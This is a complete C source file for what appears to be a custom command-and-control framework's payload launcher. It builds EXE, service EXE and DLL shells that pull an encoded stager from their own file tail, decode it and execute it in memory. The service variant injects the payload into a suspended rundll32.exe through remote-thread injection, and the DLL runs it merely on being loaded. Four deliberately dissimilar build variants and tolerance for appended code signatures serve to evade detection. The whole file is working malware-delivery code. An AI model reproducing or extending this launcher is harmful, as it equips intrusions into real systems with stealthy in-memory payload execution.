/* shells/shell.c - the staged EXE, service EXE and DLL of ours (2026-12-08).
 *
 * What the official small templates were for: a file that carries a stager and
 * starts it. The team server writes
 *
 *     the image as linked here | pad | the payload, encoded | pad | 28 bytes
 *
 * and touches nothing in the image. The 28 bytes, little-endian: magic (4,
 * this variant's), version (2), kind (2), length (4), key (4), the payload's
 * offset in the file (8), the encoded payload's bytes added up (4). They are
 * the last bytes of the file as it is written, and the shell looks for them
 * from the end backwards: what is signed afterwards has a code signature
 * behind them (SHL_BEHIND). The shell opens its own file, finds the
 * record, takes the payload out, decodes it, makes it executable and calls its
 * first byte - the way every launcher of ours starts a stager: no argument that
 * means anything, and what it returns is the exit code. A stager does not
 * return: the beacon ends its thread (on a failure the stager ends it itself,
 * with 0xE001..).
 *
 * Three kinds (/DSHL_KIND): 1 = EXE, 2 = service EXE, 3 = DLL.
 *   EXE           a windowless program; it ends with the payload's exit code.
 *   service EXE   started by the service manager: the payload is handed to a
 *                 rundll32.exe of the shell's own bitness, created suspended -
 *                 its main thread is never resumed - and the service reports
 *                 itself stopped. The session's image is rundll32.exe, as with
 *                 the official one. Started any other way it is the EXE.
 *   DLL           the four names the official one exports (StartW for rundll32,
 *                 DllRegisterServer / DllUnregisterServer for regsvr32,
 *                 DllGetClassObject), each ending with the payload's exit code;
 *                 and DllMain starts the payload on process attach too, so a
 *                 process that only loads the file runs it as well. It is
 *                 started once, by whichever comes first.
 *
 * Four seeds (/DSHL_SEED=0..3), and they are four programs rather than one with
 * other constants. A first version hung the differences off one bit of the
 * seed, and two seeds came out 0.96 alike (zig's build, 2026-12-08); they are
 * spread since, so that any two seeds differ in three of them at least (the
 * DLL, which always starts a thread, in two), and each has a codec of its own:
 *
 *   seed  codec        the file   the payload is  the APIs  its page      the thread      build
 *     0   byte XOR     ReadFile   called here     A        RX + WPM     (remote)       /O1
 *     1   dword XOR    ReadFile   a thread        W        RW -> RX     CreateThread   /O2
 *     2   byte add     a mapping  a thread        A        RW -> RX     CreateThread   /O2
 *     3   rotate XOR   a mapping  called here     W        RX + WPM     (remote)       /O1
 *
 * (the DLL always starts a thread: 0 and 3 by CreateRemoteThread into its own
 * process, 1 and 2 by CreateThread. "RW -> RX": allocated writable, made
 * executable with VirtualProtect. "RX + WPM": allocated executable, written
 * through WriteProcessMemory.) A variant has only its own way compiled in.
 *
 * A normal PE with a real IAT (kernel32; advapi32 for the service), as
 * udrl/hostexe.c is: none of the COFF packer's rules apply. No CRT is run - the
 * entry is ours - so nothing here may need one that is initialized: no struct
 * initializer, no memcpy, the copies go through volatile bytes.
 *
 * What the shell ends with when it did not get to the payload: 0xE011 the file
 * has no record of this variant's in its last bytes (another kind, another
 * magic - an image with nothing behind it is one), 0xE012 the record points
 * outside the file, past the limit or behind itself, 0xE013 no memory, no
 * protection or no thread, 0xE014 the file could not be opened or read, or is
 * shorter than a record, 0xE015 the handoff to rundll32.exe failed, 0xE016
 * what lies where the record points does not add up to what was written (the
 * record carries the sum of the encoded bytes): a file changed or cut behind
 * the record ends here, not in a fault inside what it would have run. */
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0601
#endif
#include <windows.h>

#include "shells.h"

typedef unsigned long long QWORD;

#define SHL_VERSION 1
#define SHL_EXE 1
#define SHL_SVC 2
#define SHL_DLL 3
#ifndef SHL_KIND
#define SHL_KIND SHL_EXE
#endif
#ifndef SHL_SEED
#define SHL_SEED 0
#endif
/* what a payload may be long: 16 MB, what a stager's stage buffer holds
 * (stagers/stager.h). A limit for sanity - no stager comes near it */
#define SHL_CAP 0x1000000
/* how far back from the end of the file the record is looked for. The team
 * server writes it last; what puts bytes behind it afterwards is a code
 * signature - the team server's own signer (jsign) and signtool append theirs
 * at the end of the file, 3-12 KB. Measured 2026-12-09 (_re/shl_signcheck.py):
 * a file signed as it is kept a signature Windows accepts, and the shell of
 * the first build, which read the last 28 bytes and nothing else, refused it
 * (0xE011); jsign's signature with one certificate and no time stamp was
 * 7,296-7,298 bytes. A signature put in front of the payload and the record
 * instead made Windows say the file was not signed: the end is the only place
 * it takes. */
#define SHL_BEHIND 0x10000

/* what the seeds are to each other (the table at the top) */
#define SHL_CODEC (SHL_SEED & 3)
#define SHL_MAPPED (SHL_SEED >> 1)
#define SHL_WIDE (SHL_SEED & 1)
#if SHL_KIND == SHL_DLL
#define SHL_IN_THREAD 1
#else
#define SHL_IN_THREAD (SHL_SEED == 1 || SHL_SEED == 2)
#endif
/* the payload's page: writable memory made executable, or executable memory
 * written through WriteProcessMemory (seeds 0 and 3) */
#define SHL_WPM ((((SHL_SEED) + 1) & 3) < 2)
/* the thread: CreateThread, or CreateRemoteThread into this process (seeds 0 and 1) */
#define SHL_REMOTE_THREAD (SHL_SEED < 2)

#if SHL_WIDE
/* the file, rundll32.exe and the service manager by their wide names */
#define SHL_ModuleName GetModuleFileNameW
#define SHL_Open CreateFileW
#define SHL_MapFile CreateFileMappingW
#define SHL_SystemDirectory GetSystemDirectoryW
#define SHL_CreateProcess CreateProcessW
#define SHL_Dispatcher StartServiceCtrlDispatcherW
#define SHL_Handler RegisterServiceCtrlHandlerW
#define SHL_TEXT(x) L##x
typedef wchar_t SHL_CHAR;
typedef STARTUPINFOW SHL_STARTUP;
typedef SERVICE_TABLE_ENTRYW SHL_TABLE;
#else
#define SHL_ModuleName GetModuleFileNameA
#define SHL_Open CreateFileA
#define SHL_MapFile CreateFileMappingA
#define SHL_SystemDirectory GetSystemDirectoryA
#define SHL_CreateProcess CreateProcessA
#define SHL_Dispatcher StartServiceCtrlDispatcherA
#define SHL_Handler RegisterServiceCtrlHandlerA
#define SHL_TEXT(x) x
typedef char SHL_CHAR;
typedef STARTUPINFO SHL_STARTUP;
typedef SERVICE_TABLE_ENTRY SHL_TABLE;
#endif

#define SHL_NO_RECORD 0xE011
#define SHL_NO_ROOM 0xE012
#define SHL_NO_MAKE 0xE013
#define SHL_NO_FILE 0xE014
#define SHL_NO_HANDOFF 0xE015
#define SHL_BAD_PAYLOAD 0xE016

#pragma pack(push, 1)
typedef struct {
    DWORD magic;
    WORD version;
    WORD kind;
    DWORD length;
    DWORD key;
    QWORD offset;
    DWORD sum;      /* the encoded payload's bytes, added up (32 bits) */
} SHL_RECORD;
#pragma pack(pop)

#ifdef SHL_ZIG
/* only the pre-check build on a machine without MSVC (build.py --toolchain
 * zig): zig has lld-link take _tls_index along, and nothing defines it when
 * no CRT is linked. Not in what ships. */
DWORD _tls_index = 0;
#endif

/* how a thread calls the first byte: one argument, the callee's to remove */
typedef DWORD (WINAPI *SHL_ENTRY)(void *);

static HMODULE g_self;
static HANDLE g_thread;   /* the payload's thread, once there is one */
static DWORD g_state;     /* 0: none started, 1: the thread is being made or runs, 2: it could not be made */

/* the room the record leaves: the payload lies before the record, is not
 * nothing and not past the limit. `until` is where the record starts in the
 * file. (The sum is taken without an overflow: an offset near 2^64 added to a
 * length would wrap and pass a check written the other way.) */
static DWORD shl_check(const SHL_RECORD *r, QWORD until)
{
    if (r->length == 0 || r->length > SHL_CAP)
        return SHL_NO_ROOM;
    if (r->offset >= until || r->length > until - r->offset)
        return SHL_NO_ROOM;
    return 0;
}

/* little-endian reads of bytes that may lie anywhere: through volatile, no
 * cast of an unaligned place to a wider type */
static WORD shl_u16(const unsigned char *at)
{
    return (WORD)(at[0] | (at[1] << 8));
}

static DWORD shl_u32(const unsigned char *at)
{
    return (DWORD)at[0] | ((DWORD)at[1] << 8) | ((DWORD)at[2] << 16) | ((DWORD)at[3] << 24);
}

/* where in the file's last `n` bytes the record of this shell is: the last
 * place first, then backwards - what was signed afterwards lies behind it.
 * A place is the record when its magic, version and kind are this shell's;
 * what it says about the payload is shl_check's. -> the offset in `tail`, or
 * (DWORD)-1 */
static DWORD shl_find(const unsigned char *tail, DWORD n)
{
    DWORD back;

    for (back = 0; back + sizeof(SHL_RECORD) <= n; back++) {
        const unsigned char *at = tail + (n - sizeof(SHL_RECORD) - back);

        if (shl_u32(at) == SHL_MAGIC && shl_u16(at + 4) == SHL_VERSION && shl_u16(at + 6) == SHL_KIND)
            return n - sizeof(SHL_RECORD) - back;
    }
    return (DWORD)-1;
}

/* the encoded bytes, added up: what the record's last field carries */
static DWORD shl_sum(const unsigned char *encoded, DWORD length)
{
    DWORD i, sum = 0;

    for (i = 0; i < length; i++)
        sum += encoded[i];
    return sum;
}

static void shl_decode(unsigned char *payload, DWORD length, DWORD key)
{
    volatile unsigned char *out = (volatile unsigned char *)payload;
    DWORD i;
#if SHL_CODEC == 0
    unsigned char k = (unsigned char)key;
    for (i = 0; i < length; i++)
        out[i] = (unsigned char)(payload[i] ^ k);
#elif SHL_CODEC == 1
    for (i = 0; i < length; i++)
        out[i] = (unsigned char)(payload[i] ^ ((unsigned char *)&key)[i & 3]);
#elif SHL_CODEC == 2
    /* the file has payload + key (format.py): the key comes off again */
    for (i = 0; i < length; i++)
        out[i] = (unsigned char)(payload[i] - (unsigned char)key);
#else
    unsigned char k = (unsigned char)key;
    unsigned s;
    for (i = 0; i < length; i++) {
        s = i & 7;
        out[i] = (unsigned char)(payload[i] ^ (unsigned char)((k << s) | (k >> (8 - s))));
    }
#endif
}

/* the payload out of our own file: allocated and decoded, writable; *length
 * and *why are the payload's size and the code to end with when there is none.
 * The record is found in the last SHL_BEHIND bytes of the file (shl_find) - in
 * a mapping of it, or in a scratch buffer read for that - and the payload is
 * read from where the record says. */
static unsigned char *shl_load(DWORD *length, DWORD *why)
{
    SHL_CHAR path[MAX_PATH + 8];
    HANDLE file, map;
    LARGE_INTEGER size;
    SHL_RECORD r;
    unsigned char *payload, *scratch;
    const unsigned char *view;
    DWORD problem, n, here, i;
    QWORD total, until;
    volatile unsigned char *into;

    *why = SHL_NO_FILE;
    *length = 0;
    if (SHL_ModuleName(g_self, path, MAX_PATH) == 0)
        return NULL;
    file = SHL_Open(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                    NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE)
        return NULL;
    payload = NULL;
    map = NULL;
    view = NULL;
    scratch = NULL;
    if (!GetFileSizeEx(file, &size))
        goto done;
    total = (QWORD)size.QuadPart;
    if (total <= sizeof(SHL_RECORD))
        goto done;
    n = total < SHL_BEHIND ? (DWORD)total : (DWORD)SHL_BEHIND;
    here = (DWORD)-1;
#if SHL_MAPPED
    map = SHL_MapFile(file, NULL, PAGE_READONLY, 0, 0, NULL);
    view = map ? (const unsigned char *)MapViewOfFile(map, FILE_MAP_READ, 0, 0, 0) : NULL;
    if (!view)
        goto done;
    here = shl_find(view + (SIZE_T)(total - n), n);
    if (here == (DWORD)-1) {
        *why = SHL_NO_RECORD;
        goto done;
    }
    into = (volatile unsigned char *)&r;
    for (i = 0; i < sizeof(SHL_RECORD); i++)
        into[i] = view[(SIZE_T)(total - n + here) + i];
#else
    {
        LARGE_INTEGER at;
        DWORD got;

        scratch = (unsigned char *)VirtualAlloc(NULL, n, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
        if (!scratch) {
            *why = SHL_NO_MAKE;
            goto done;
        }
        at.QuadPart = (LONGLONG)(total - n);
        got = 0;
        if (!SetFilePointerEx(file, at, NULL, FILE_BEGIN) || !ReadFile(file, scratch, n, &got, NULL) || got != n)
            goto done;
        here = shl_find(scratch, n);
        if (here == (DWORD)-1) {
            *why = SHL_NO_RECORD;
            goto done;
        }
        into = (volatile unsigned char *)&r;
        for (i = 0; i < sizeof(SHL_RECORD); i++)
            into[i] = scratch[here + i];
    }
#endif
    /* the payload lies before the record, wherever behind the end the record is */
    until = (QWORD)(total - n) + here;
    problem = shl_check(&r, until);
    if (problem) {
        *why = problem;
        goto done;
    }
    payload = (unsigned char *)VirtualAlloc(NULL, r.length, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (!payload) {
        *why = SHL_NO_MAKE;
        goto done;
    }
    into = (volatile unsigned char *)payload;
#if SHL_MAPPED
    for (i = 0; i < r.length; i++)
        into[i] = view[(SIZE_T)r.offset + i];
#else
    {
        LARGE_INTEGER at;
        DWORD got;

        at.QuadPart = (LONGLONG)r.offset;
        got = 0;
        if (!SetFilePointerEx(file, at, NULL, FILE_BEGIN) || !ReadFile(file, payload, r.length, &got, NULL) || got != r.length) {
            VirtualFree(payload, 0, MEM_RELEASE);
            payload = NULL;
            goto done;
        }
    }
#endif
    if (shl_sum(payload, r.length) != r.sum) {
        VirtualFree(payload, 0, MEM_RELEASE);
        payload = NULL;
        *why = SHL_BAD_PAYLOAD;
        goto done;
    }
    *length = r.length;
    shl_decode(payload, r.length, r.key);
done:
    if (scratch)
        VirtualFree(scratch, 0, MEM_RELEASE);
    CloseHandle(file);
    if (map) {
        if (view)
            UnmapViewOfFile((LPCVOID)view);
        CloseHandle(map);
    }
    return payload;
}

/* The body of the payload's thread, and of the direct call. What the payload
 * returns is the exit code (the stagers' self-test stage returns the sum of its
 * own bytes), and the thread ends here with it: this function does not come
 * back. It calls the payload the way a thread is called, with one argument of
 * the callee's to remove - and a callee that returns may leave it there: the
 * stagers of ours end with ret 4, the test stage with ret. Behind a callee
 * like that the stack pointer is four bytes from where the compiler thinks it
 * is, so nothing may follow the call that reads a slot written before it -
 * least of all a return, which takes its address from the stack: the first
 * zig build of the service exe returned through the slot a saved register had
 * been in. What follows is ExitThread with the payload's own number, a call
 * that never comes back (the number is in a register, or spilled and read
 * back at the same shifted stack pointer). On the only thread of a process
 * ExitThread ends the process with the same code. */
#if defined(_MSC_VER)
#define SHL_NORETURN __declspec(noreturn)
#else
#define SHL_NORETURN
#endif
static SHL_NORETURN void shl_run(void)
{
    DWORD length = 0, why = SHL_NO_FILE;
    unsigned char *page = shl_load(&length, &why);
    DWORD code = why;

    if (page != NULL) {
#if SHL_WPM
        {
            unsigned char *blob = page;
            SIZE_T written = 0;

            page = (unsigned char *)VirtualAlloc(NULL, length, MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READ);
            if (page == NULL) {
                code = SHL_NO_MAKE;
                goto end;
            }
            if (!WriteProcessMemory(GetCurrentProcess(), page, blob, length, &written) || written != (SIZE_T)length) {
                code = SHL_NO_MAKE;
                goto end;
            }
            VirtualFree(blob, 0, MEM_RELEASE);
        }
#else
        {
            DWORD old;

            if (!VirtualProtect(page, length, PAGE_EXECUTE_READ, &old)) {
                code = SHL_NO_MAKE;
                goto end;
            }
        }
#endif
        code = ((SHL_ENTRY)page)(NULL);
    }
end:
    ExitThread(code);
}

/* the thread's body, declared the way a thread's is (ending with a DWORD):
 * it calls shl_run, which ends the thread, and never gets to return */
static DWORD WINAPI shl_go(void *nothing)
{
    (void)nothing;
    shl_run();
    return 0;
}

#if SHL_IN_THREAD
/* the payload's thread, once: its handle, or NULL when another call is making
 * it or could not */
static HANDLE shl_start(void)
{
    HANDLE thread;

    if (g_state != 0)
        return NULL;
    g_state = 1;
#if SHL_REMOTE_THREAD
    thread = CreateRemoteThread(GetCurrentProcess(), NULL, 0, shl_go, NULL, 0, NULL);
#else
    thread = CreateThread(NULL, 0, shl_go, NULL, 0, NULL);
#endif
    if (thread == NULL) {
        g_state = 2;
        return NULL;
    }
    g_thread = thread;
    return thread;
}
#endif

/* the EXE's way: the payload on a thread that is waited for, or on this one
 * (shl_run ends this thread, and with it the process - it does not come back) */
static void shl_exe(void)
{
#if SHL_IN_THREAD
    DWORD code = SHL_NO_MAKE;
    HANDLE thread = shl_start();

    if (thread != NULL) {
        if (WaitForSingleObject(thread, INFINITE) == WAIT_OBJECT_0)
            GetExitCodeThread(thread, &code);
    }
    ExitProcess(code);
#else
    shl_run();
    ExitProcess(SHL_NO_MAKE);
#endif
}

#if SHL_KIND == SHL_SVC
static SERVICE_STATUS_HANDLE g_status;

static void shl_report(DWORD state, DWORD exit_code)
{
    static SERVICE_STATUS status;

    status.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    status.dwCurrentState = state;
    status.dwControlsAccepted = 0;
    status.dwWin32ExitCode = exit_code;
    status.dwCheckPoint = 0;
    status.dwWaitHint = 0;
    if (g_status != NULL)
        SetServiceStatus(g_status, &status);
}

static void WINAPI shl_control(DWORD control)
{
    if (control == SERVICE_CONTROL_STOP || control == SERVICE_CONTROL_SHUTDOWN) {
        shl_report(SERVICE_STOPPED, 0);
        ExitProcess(0);
    }
}

/* to a rundll32.exe of this bitness, created suspended and left so: the payload
 * is written into it and a thread of its own starts at the first byte */
static DWORD shl_handoff(void)
{
    SHL_CHAR path[MAX_PATH + 8];
    static SHL_CHAR command[MAX_PATH + 40];
    static SHL_STARTUP startup;
    static PROCESS_INFORMATION process;
    DWORD length = 0, why = SHL_NO_FILE, tid, n, i, made;
    unsigned char *payload = shl_load(&length, &why);
    unsigned char *memory;
    HANDLE thread;
    volatile SHL_CHAR *into;

    if (payload == NULL)
        return why;
    n = SHL_SystemDirectory(path, MAX_PATH - 24);
    if (n == 0 || n > MAX_PATH - 24)
        return SHL_NO_HANDOFF;
    into = (volatile SHL_CHAR *)command;
    for (i = 0; i < n; i++)
        into[i] = path[i];
    for (i = 0; i < 14; i++)
        into[n + i] = SHL_TEXT("\\rundll32.exe")[i];
    if (!SHL_CreateProcess(command, command, NULL, NULL, FALSE, CREATE_SUSPENDED | CREATE_NO_WINDOW,
                           NULL, NULL, &startup, &process))
        return SHL_NO_HANDOFF;
#if SHL_WPM
    memory = (unsigned char *)VirtualAllocEx(process.hProcess, NULL, length, MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READ);
#else
    {
        DWORD old;

        memory = (unsigned char *)VirtualAllocEx(process.hProcess, NULL, length, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
        made = memory != NULL;
        if (made)
            made = WriteProcessMemory(process.hProcess, memory, payload, length, NULL);
        if (made)
            made = VirtualProtectEx(process.hProcess, memory, length, PAGE_EXECUTE_READ, &old);
    }
#endif
#if SHL_WPM
    made = memory != NULL;
    if (made)
        made = WriteProcessMemory(process.hProcess, memory, payload, length, NULL);
#endif
    thread = NULL;
    if (made)
        thread = CreateRemoteThread(process.hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)memory, NULL, 0, &tid);
    CloseHandle(process.hThread);
    CloseHandle(process.hProcess);
    if (thread == NULL)
        return SHL_NO_HANDOFF;
    CloseHandle(thread);
    return 0;
}

/* the service's main: the name in the table is empty and that is enough on
 * the service manager's side - measured on the workstation (2026-12-09): a
 * service of any name starts, is handed its payload and reports STOPPED */
static void WINAPI shl_service_main(DWORD argc, SHL_CHAR **argv)
{
    DWORD code;

    (void)argc;
    (void)argv;
    g_status = SHL_Handler(SHL_TEXT(""), shl_control);
    shl_report(SERVICE_START_PENDING, 0);
    code = shl_handoff();
    shl_report(SERVICE_STOPPED, code);
    ExitProcess(code);
}
#endif

#if SHL_KIND == SHL_DLL
/* what every export does: the thread another entry started is waited for, or
 * started here and waited for; what the payload ended with is the return value */
static DWORD shl_run_or_wait(void)
{
    DWORD code = SHL_NO_MAKE;
    HANDLE thread = shl_start();

    if (thread == NULL) {
        while (g_state == 1 && g_thread == NULL)
            Sleep(1);
        if (g_state != 1)
            return SHL_NO_MAKE;
        thread = g_thread;
    }
    if (WaitForSingleObject(thread, INFINITE) == WAIT_OBJECT_0)
        GetExitCodeThread(thread, &code);
    return code;
}

/* how the four are exported: under MSVC by shells/shell.def at the link (the
 * SDK declares DllGetClassObject as an import in one of its headers, and a
 * definition with __declspec(dllexport) beside that is C2375; and the .def
 * gives the names undecorated whatever the compiler does with a __stdcall
 * one on x86); elsewhere, by the declaration */
#if defined(_MSC_VER)
#define SHL_EXPORT
#else
#define SHL_EXPORT __declspec(dllexport)
#endif

SHL_EXPORT DWORD WINAPI StartW(HWND window, HINSTANCE instance, LPWSTR command, int show)
{
    (void)window;
    (void)instance;
    (void)command;
    (void)show;
    return shl_run_or_wait();
}

/* the three the SDK declares (objbase.h, combaseapi.h): its prototypes, or they do not compile */
SHL_EXPORT HRESULT WINAPI DllRegisterServer(void)
{
    return (HRESULT)shl_run_or_wait();
}

SHL_EXPORT HRESULT WINAPI DllUnregisterServer(void)
{
    return (HRESULT)shl_run_or_wait();
}

SHL_EXPORT HRESULT WINAPI DllGetClassObject(REFCLSID clsid, REFIID iid, LPVOID *out)
{
    (void)clsid;
    (void)iid;
    (void)out;
    return (HRESULT)shl_run_or_wait();
}

/* the entry the loader calls: on process attach the payload's thread is started
 * and not waited for - the loader lock is held here, and the thread begins when
 * it is let go */
BOOL WINAPI shl_dlmain(HINSTANCE instance, DWORD reason, LPVOID reserved)
{
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        g_self = instance;
        shl_start();
    }
    return TRUE;
}
#else
void shl_entry(void)
{
#if SHL_KIND == SHL_SVC
    SHL_TABLE table[2];

    table[0].lpServiceName = SHL_TEXT("");
    table[0].lpServiceProc = shl_service_main;
    table[1].lpServiceName = NULL;
    table[1].lpServiceProc = NULL;
    /* it comes back when the service has stopped - and does not come back at
     * all when this is not the service manager's start */
    if (SHL_Dispatcher(table))
        ExitProcess(0);
#endif
    shl_exe();
}
#endif
